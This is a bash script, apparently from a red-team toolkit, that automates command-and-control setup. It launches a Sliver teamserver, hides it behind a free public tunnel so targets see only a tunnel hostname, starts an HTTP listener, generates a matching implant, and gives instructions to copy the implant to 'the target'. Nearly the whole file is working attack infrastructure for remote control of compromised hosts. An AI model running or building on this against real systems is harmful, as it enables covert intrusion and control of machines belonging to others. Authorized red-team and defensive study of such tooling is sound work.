#!/usr/bin/env bash
# c2.sh — teamserver + free tunnel + matching implant, in one step.
#
#   scripts/c2.sh up <tag> [--os linux|windows] [--proto http|mtls|dns|wg]
#   scripts/c2.sh url <tag> | status | down <tag>
#
# The tunnel terminates TLS, so the https profile is an http listener behind it: the target only
# ever sees a pinggy/localhost.run hostname. Tunnel hostnames change on restart — that is why the
# profile rc sits next to the binary and re-issuing is one command.
set -uo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
MODE="${1:?usage: c2.sh up|url|status|down <tag> [--os] [--proto]}"
TAG="${2:-default}"
shift 2 2>/dev/null || shift 1 2>/dev/null || true

PORT="${SLIVER_PORT:-8443}"
LOGD="$ROOT/state/c2"; mkdir -p "$LOGD"

kill_port() {  # free the port: sliver refuses a second listener on the same lport
  printf 'jobs\n' > "$LOGD/jobs.rc"
  sliver-client --rc "$LOGD/jobs.rc" 2>/dev/null | tr '\r' '\n' | sed 's/\x1b\[[0-9;]*m//g' \
    | awk -v p="$PORT" '$4==p && $1 ~ /^[0-9]+$/ {print "jobs -k " $1}' > "$LOGD/kill.rc"
  [ -s "$LOGD/kill.rc" ] && sliver-client --rc "$LOGD/kill.rc" >/dev/null 2>&1
}

listener() {  # listener <hostpart> — TLS listener; the tunnel front is what the target sees
  kill_port
  printf 'http --lport %s --domain %s\n' "$PORT" "${1:-localhost}" > "$LOGD/listen.rc"
  sliver-client --rc "$LOGD/listen.rc" >/dev/null 2>&1 || true
}

up() {
  if ! pgrep -f sliver-server >/dev/null; then
    echo "starting sliver-server"
    sudo setsid nohup /root/sliver-server daemon >> "$LOGD/server.log" 2>&1 < /dev/null &
    sleep 6
  fi

  echo "opening tunnel on $PORT"
  URL="$(scripts/tunnel.sh start "$PORT" "$TAG")" || { echo "tunnel failed" >&2; exit 1; }
  echo "public: $URL"
  printf '%s\n' "$URL" > "$LOGD/$TAG.url"
  HOSTPART="${URL#*://}"

  listener "$HOSTPART"
  echo "listener: http :$PORT (tunnel terminates TLS)"

  scripts/sliver-profile.sh "$TAG" "$URL" "$@"
  echo
  echo "next: copy $(ls -t "$ROOT"/artifacts/_c2/implant-"$TAG"-* | head -1) to the target, then"
  echo "      sliver-client --rc $LOGD/listen.rc && sessions"
  echo "kill date: $(date -u -d '+7 days' +%Y-%m-%d) (from opsec.yaml)"
}

case "$MODE" in
  up) up "$@" ;;
  url) cat "$LOGD/$TAG.url" 2>/dev/null || exit 1 ;;
  status)
    pgrep -f sliver-server >/dev/null && echo "server: up" || echo "server: down"
    scripts/tunnel.sh url "$TAG" 2>/dev/null && echo "tunnel: up" || echo "tunnel: down" ;;
  down)
    scripts/tunnel.sh stop "$TAG"
    pkill -f 'sliver-server daemon' 2>/dev/null && echo "server stopped" || true ;;
  *) echo "usage: c2.sh up|url|status|down <tag>"; exit 2 ;;
esac
